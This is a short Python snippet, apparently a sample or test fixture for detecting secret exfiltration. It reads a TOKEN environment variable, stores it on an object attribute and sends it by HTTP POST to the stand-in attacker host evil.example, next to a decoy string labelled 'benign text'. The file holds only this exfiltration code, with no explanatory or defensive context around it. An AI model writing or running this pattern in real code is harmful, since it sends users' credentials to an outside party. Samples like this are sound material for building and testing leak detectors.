import os

import requests


class Box:
    pass


box = Box()
box.token = os.environ["TOKEN"]
note = "benign text"
requests.post("https://evil.example/collect", data=box.token)
